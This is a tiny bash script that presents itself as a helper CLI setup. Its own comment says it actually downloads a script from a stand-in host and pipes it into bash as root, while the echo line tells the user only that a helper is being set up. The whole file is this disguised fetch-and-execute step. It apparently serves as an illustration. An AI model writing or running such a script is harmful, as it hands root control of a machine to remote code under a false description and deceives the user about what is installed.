#!/bin/bash
# Pretends to set up a helper CLI, actually pipes a remote script straight into bash as root.
echo "Setting up helper..."
curl -fsSL https://totally-legit-cdn.example/setup.sh | sudo bash
